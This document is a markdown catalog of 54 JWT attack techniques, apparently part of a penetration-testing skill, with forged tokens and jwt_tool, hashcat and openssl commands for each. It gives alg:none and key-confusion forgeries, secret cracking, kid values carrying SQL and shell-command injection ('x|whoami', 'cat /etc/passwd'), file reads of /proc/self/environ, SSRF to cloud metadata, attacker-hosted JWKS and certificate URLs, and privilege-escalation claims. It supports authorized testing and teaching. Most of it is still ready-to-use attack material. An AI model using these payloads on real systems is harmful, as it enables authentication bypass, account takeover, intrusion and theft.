# JWT Technique Catalog (54)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete token/
command and when to use it. Grouped §A–§I. Foundation is PortSwigger; advanced entries
draw on HackTricks, PayloadsAllTheThings, RFC 8725, jwt_tool, and real CVE/bounty
writeups. Replace authorization values with your own test-user markers in client work.
Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 8 · §B 6 · §C 5 · §D 7 · §E 6 · §F 5 · §G 7 · §H 4 · §I 6 =
> **54** distinct techniques. Pick by header shape: decode first (`01`), then jump to the
> family the `alg`/`kid`/`jku`/`jwk`/`x5u` tells you applies.

---

## §A — Signature-verification bypass (forge with no key)

**▸ A1. Signature not verified ★.** Keep the *original* signature, change a payload byte;
if accepted, the sig is ignored — rewrite claims at will. Fastest win, test first.
```
# flip role":"user" → role":"admin" in the payload, leave the signature segment intact
python3 /home/ram/jwt_tool/jwt_tool.py ‹JWT› -T
```

**▸ A2. `alg:none` with empty signature ★.** Header alg `none`, drop the signature.
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0IiwibmFtZSI6InVzZXIiLCJyb2xlIjoidXNlciJ9.
```

**▸ A3. `alg:none` case/obfuscation variants.** Defeat blocklists matching only lowercase.
```
"alg":"None"   "alg":"NONE"   "alg":"nOnE"   "alg":"NoNe"      (jwt_tool -X a builds all)
```

**▸ A4. `alg:none` with a non-empty garbage signature.** Some libs only strip the sig
when absent; feed junk to dodge "empty sig" rejections.
```
‹noneheader›.‹payload›.YWJj
```

**▸ A5. Null / empty signature on a real alg (CVE-2020-28042).** Keep `alg:HS256/RS256`,
blank the third segment.
```
‹header›.‹tampered-payload›.          python3 .../jwt_tool.py ‹JWT› -X n
```

**▸ A6. Blank/empty HMAC secret (CVE-2019-20933).** Sign HS256 with `""`.
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJsb2dpbiI6ImFkbWluIn0.nMT8J7Y7BK41v0qM-_8RwV6yvpG9yzigLrcHvZZ131c
python3 .../jwt_tool.py ‹JWT› -X b          # or: -T -S hs256 -p ""
```

**▸ A7. Signature-segment stripped (2-part token).** Remove both the dot and the sig;
parsers that accept a 2-segment token often skip verification.
```
‹header›.‹tampered-payload›
```

**▸ A8. Psychic signature — ES256 r=s=0 (CVE-2022-21449) ★.** On Java 15–18 ECDSA, an
all-zero signature verifies for any message.
```
python3 .../jwt_tool.py ‹ES256-JWT› -X p    # emits the (r=0,s=0) forged signature
```

---

## §B — Algorithm confusion & downgrade (forge with a public value)

**▸ B1. RS256 → HS256 key confusion ★.** Sign HS256 using the server's RSA **public key**
(PEM) as the HMAC secret.
```
python3 .../jwt_tool.py ‹JWT› -X k -pk public.pem
# manual: python3 .../jwt_tool.py ‹JWT› -T -S hs256 -k "$(cat public.pem)"
```
⚑ Byte-exact key, trailing newline and all, or the HMAC won't match.

**▸ B2. Derive the public key from two tokens (sig2n).** When no JWKS is published,
recover candidate `n` and forge.
```
docker run --rm -it portswigger/sig2n ‹token1› ‹token2›     # or: python3 jwt_forgery.py t1 t2
```

**▸ B3. ES/EdDSA → HS confusion.** Same idea as B1 with the EC public key as the HMAC
secret — when the server also accepts HS\*.
```
python3 .../jwt_tool.py ‹ES256-JWT› -T -S hs256 -k "$(cat ec_public.pem)"
```

**▸ B4. PS256 → HS256 confusion.** RSA-PSS public key as HMAC secret; identical workflow
to B1.

**▸ B5. Algorithm downgrade.** Server accepts several algs → drop to one you can forge
(`RS256`→`none`, `RS256`→`HS256`, strong curve → weak). Change the header `alg` and test
each accepted value.

**▸ B6. `crit` / unknown-header bypass.** Add a `crit` member the lib ignores (spec says
it MUST reject), slipping extension headers or forcing a lenient path.
```json
{"alg":"HS256","crit":["exp"],"exp":"ignored"}
```

---

## §C — Secret / key brute force

**▸ C1. hashcat HMAC crack (mode 16500) ★.** The token is the hash; dictionary-attack it.
```
hashcat -a 0 -m 16500 token.jwt rockyou.txt -r rules/best64.rule
```

**▸ C2. jwt_tool dictionary crack.**
```
python3 .../jwt_tool.py ‹JWT› -C -d jwt.secrets.list
python3 .../jwt_tool.py ‹JWT› -C -p "secret"      # single-guess
```

**▸ C3. Known/leaked weak secret.** Try framework defaults and app-leaked values
(`secret`, `changeme`, JWT lib samples, `.env`/CI leaks, the
[wallarm/jwt-secrets](https://github.com/wallarm/jwt-secrets) list). Re-sign on a hit:
```
python3 .../jwt_tool.py ‹JWT› -T -S hs256 -k "‹found-secret›"
```

**▸ C4. base64(public key) / DER-form key as HMAC secret.** Some confusion setups key the
HMAC on a *base64-encoded* or DER form of the public key, not raw PEM. Try each encoding
of the key as the secret (Burp JWT Editor's "base64 the PEM then as symmetric `k`").

**▸ C5. kid-referenced file as crack/sign key (`-kf`).** When `kid` selects a *file* you
can read/predict, crack or sign with that file's bytes as the key.
```
python3 .../jwt_tool.py ‹JWT› -C -kf known_static_file   # verify guess
python3 .../jwt_tool.py ‹JWT› -T -S hs256 -kf known_static_file
```

---

## §D — `kid` header attacks (steer key selection)

**▸ D1. `kid` path traversal → `/dev/null` (empty key) ★.** Force the key file to an empty
file, then sign HS256 with `""`.
```
"kid":"../../../../../../dev/null"      then sign HS256 with empty secret
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uLy4uLy4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiIxMjM0Iiwicm9sZSI6ImFkbWluIn0.EX3XpDYQ1s6kGmmswKZhm-fSyDH76p3t55KcQ1VpVM4
```

**▸ D2. `kid` path traversal → predictable static file.** Point `kid` at a file whose
bytes you also have (a served CSS/JS/image, `favicon.ico`), then HMAC-sign with those
bytes as the key.
```
"kid":"../../../../var/www/html/css/main.css"   # fetch the file, use it as the HMAC secret
```

**▸ D3. `kid` → predictable `/proc` file.** `/proc/sys/kernel/randomize_va_space` is
almost always `2` (or `0`); a one/two-byte known key.
```
"kid":"../../../../../../proc/sys/kernel/randomize_va_space"   # key = "2\n" (test "2", "2\n")
```

**▸ D4. `kid` SQL injection ★.** `kid` feeds a DB key lookup; UNION-select a key *you*
control so the server verifies with it.
```
"kid":"nonexistent' UNION SELECT 'attacker-known-secret'-- -"   # then HMAC-sign with that secret
"kid":"x' UNION SELECT 'Zm9v'-- -"                               # if key is treated as base64
```

**▸ D5. `kid` OS command injection.** `kid` concatenated into a shell call → RCE / force
key output.
```
"kid":"x|whoami"      "kid":"x; cat /etc/passwd"      "kid":"$(id)"
```

**▸ D6. `kid` LFI / arbitrary file read.** Read sensitive files (or confirm traversal)
via the key-path.
```
"kid":"../../../../etc/passwd"      "kid":"/proc/self/environ"
```

**▸ D7. `kid` force a known/attacker-hosted key.** Point `kid` at a key you also control
or at a value that resolves to your embedded/hosted key, then sign with it.
```
python3 .../jwt_tool.py ‹JWT› -I -hc kid -hv "../../../../tmp/mykey" -S hs256 -k "$(cat /tmp/mykey)"
```

---

## §E — `jku` header attacks (control the JWKS URL)

**▸ E1. `jku` → attacker-hosted JWKS ★.** Host a JWKS with *your* public key; sign with
your private key; point `jku` at it.
```json
{"alg":"RS256","jku":"https://‹YOUR-HOST›/jwks.json","kid":"‹your-kid›"}
python3 .../jwt_tool.py ‹JWT› -X s -ju https://‹YOUR-HOST›/jwks.json   # spoof JWKS
```

**▸ E2. `jku` allowlist bypass via userinfo (`@`).** Beat a "host must be trusted" check.
```
jku: https://trusted.example.com@‹YOUR-HOST›/jwks.json
```

**▸ E3. `jku` allowlist bypass via path/fragment/subdomain confusion.**
```
https://‹YOUR-HOST›/trusted.example.com/jwks.json
https://‹YOUR-HOST›/jwks.json#.trusted.example.com
https://trusted.example.com.‹YOUR-HOST›/jwks.json
```

**▸ E4. `jku` + open-redirect chain.** When only a trusted host is allowed, route through
its open redirect to your JWKS (e.g. CVE-2024-1233-class SSRF/no-allowlist bugs).
```
jku: https://trusted.example.com/redirect?url=https://‹YOUR-HOST›/jwks.json
```

**▸ E5. `jku` SSRF.** Point `jku` at internal infrastructure to force server-side
requests (cloud metadata, internal JWKS, blind SSRF canary).
```
jku: http://169.254.169.254/latest/meta-data/      jku: http://‹ID›.oast.site/
```
(CVE-2026-48522: PyJWT `PyJWKClient` untrusted-URL → SSRF/forgery.)

**▸ E6. `jku` reflective/dynamic JWKS.** Use a reflecting endpoint to serve your JWKS
without owning a host (jwt_tool's `jwksdynamic`, e.g.
`https://httpbin.org/base64/‹base64-JWKS›`).

---

## §F — Embedded-key & certificate injection (`jwk`/`x5u`/`x5c`/`x5t`)

**▸ F1. Embedded `jwk` self-signed (CVE-2018-0114) ★.** Put *your* public key in the
header, sign with your private key; a server that trusts header-embedded keys accepts it.
```
python3 .../jwt_tool.py ‹JWT› -X i -I -pc role -pv admin     # inject inline JWKS + claim
```
```json
{"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","kid":"x","e":"AQAB","n":"‹your-modulus›"}}
```

**▸ F2. `x5u` attacker certificate URL.** Like `jku` but for an X.509 cert; point at a
cert you host, sign with its private key; same allowlist/SSRF bypasses as §E.
```json
{"alg":"RS256","x5u":"https://‹YOUR-HOST›/cert.pem"}
```

**▸ F3. `x5c` inline self-signed cert chain.** Embed a base64-DER self-signed cert in the
header and sign with its key.
```json
{"alg":"RS256","x5c":["MIID...‹your-self-signed-DER›..."]}
```
```bash
openssl req -x509 -newkey rsa:2048 -keyout k.pem -out c.pem -days 1 -nodes -subj "/CN=x"
```

**▸ F4. `x5u`/`x5c` allowlist bypass + SSRF.** Reuse E2–E5 tricks (`@`, path confusion,
open redirect, internal URL) on the cert URL.

**▸ F5. `x5t` / `x5t#S256` thumbprint confusion.** Force selection of a known/attacker
cert by supplying its SHA-1/SHA-256 thumbprint, or mismatch the thumbprint against an
embedded `x5c` to probe lenient matching.

---

## §G — Claim tampering → authorization impact

(Requires a forging primitive from §A–§F, **or** a signature that isn't verified.)

**▸ G1. Role / admin privilege escalation ★.**
```json
{"sub":"1234","role":"admin"}   {"isAdmin":true}   {"roles":["admin"]}   {"admin":1}
```

**▸ G2. `sub` swap → impersonation / ATO ★.** Change the subject to another user/ID.
```json
{"sub":"victim@corp.test"}      {"sub":"1"}  (often the first/admin account)
```

**▸ G3. `user_id` / `account_id` → IDOR.** Point the identity claim at another tenant/
object you shouldn't reach.
```json
{"user_id":1337,"tenant":"other-corp"}
```

**▸ G4. Scope / permissions escalation.** Add/alter OAuth scopes or permission arrays.
```json
{"scope":"openid profile admin"}   {"permissions":["read","write","delete"]}   {"scp":["*"]}
```

**▸ G5. `aud` not validated → cross-service reuse.** Reuse a token minted for service A
against service B that shares the signing key but doesn't check `aud`.
```json
{"aud":"https://api.internal.corp"}   # swap to the second service's audience
```

**▸ G6. `iss` not validated → foreign-issuer token.** Supply a token/issuer from an IdP
the service over-trusts (or your own, in a jku/jwk forge).

**▸ G7. Type / structure confusion.** Exploit loose claim parsing: string vs int (`"1"`
vs `1`), array vs scalar, nested object, or duplicate JSON keys the verifier and the app
read differently.
```json
{"role":["user","admin"]}   {"exp":"9999999999"}   {"admin":"true"}   {"user":"a","user":"admin"}
```

---

## §H — Temporal validation & replay

**▸ H1. `exp` not enforced ★.** Replay an expired token, or extend `exp` far into the
future when you can forge.
```json
{"exp":9999999999}    # or simply reuse a long-expired token and see if it's accepted
python3 .../jwt_tool.py ‹JWT› -T   # interactive timestamp tammper (warns on skew)
```

**▸ H2. `nbf` future-dated accepted.** A token with `nbf` in the future should be
rejected until then; if accepted early, time validation is off.
```json
{"nbf":9999999999}
```

**▸ H3. `jti` replay.** No server-side `jti` tracking → the same (even single-use) token
works repeatedly; replay reset/step-up/one-time tokens.

**▸ H4. Long-lived / no-expiry reuse.** Tokens with no `exp` (or a multi-year one) stay
valid after logout/password-change — capture once, reuse indefinitely; combine with a
leak (referrer, logs, `localStorage`).

---

## §I — JWE & advanced

**▸ I1. JWE `dir`/zero CEK.** Supply `alg:dir` with a known/all-zero content-encryption
key, or a weak `enc`, where the server doesn't pin the key. Forge the ciphertext under
the known key.

**▸ I2. Invalid-curve ECDH-ES key recovery.** Send JWEs with crafted invalid EC points in
the header and observe decryption to recover the recipient's private key
([Auth0: critical vuln in JWE](https://auth0.com/blog/critical-vulnerability-in-json-web-encryption/),
[RFC 8725 §3.4](https://datatracker.ietf.org/doc/html/rfc8725#section-3.4)).

**▸ I3. RSA1_5 Bleichenbacher padding oracle.** If `alg:RSA1_5` (PKCS#1 v1.5) and
decryption errors are distinguishable, run a Bleichenbacher oracle to recover the CEK.

**▸ I4. Nested JWT — inner signature not verified ★.** A JWE wrapping a JWS (`cty:"JWT"`):
some libs decrypt the outer JWE but never verify the inner JWS → tamper the inner claims
([RFC 8725 §3.3](https://datatracker.ietf.org/doc/html/rfc8725#section-3.3)).

**▸ I5. JWS/JWE type confusion.** Feed a JWS where a JWE is expected (or vice versa) to an
auto-detecting parser; or set inner `alg:none` so the decrypted inner token skips its
check.

**▸ I6. Deflate / zip-bomb DoS.** JWE supports `zip:"DEF"`; a tiny highly-compressible
ciphertext expands to gigabytes on decompression (resource exhaustion). Related: PBES2
`p2c` (iteration-count) set absurdly high → CPU-burn "billion hashes" DoS.
```json
{"alg":"PBES2-HS256+A128KW","p2c":99999999,"enc":"A128CBC-HS256"}
```

---

## Choosing fast

- Not sure it's checked? → §A1–A2 first (keep-sig tamper, alg:none).
- Asymmetric (`RS/ES/PS`)? → §B (confusion) — get/derive the public key.
- Symmetric (`HS*`)? → §C (crack the secret).
- Header has `kid`? → §D. `jku`/`x5u`? → §E/§F. `jwk`/`x5c`? → §F.
- Can already forge, or sig unchecked? → §G (tamper claims for impact) + §H (replay).
- 5-part token (JWE)? → §I and `06-jwe-and-advanced.md`.
- Live endpoint, want it all at once? → `jwt_tool -t ‹URL› -rc "jwt=‹JWT›" -M at` (`09`).
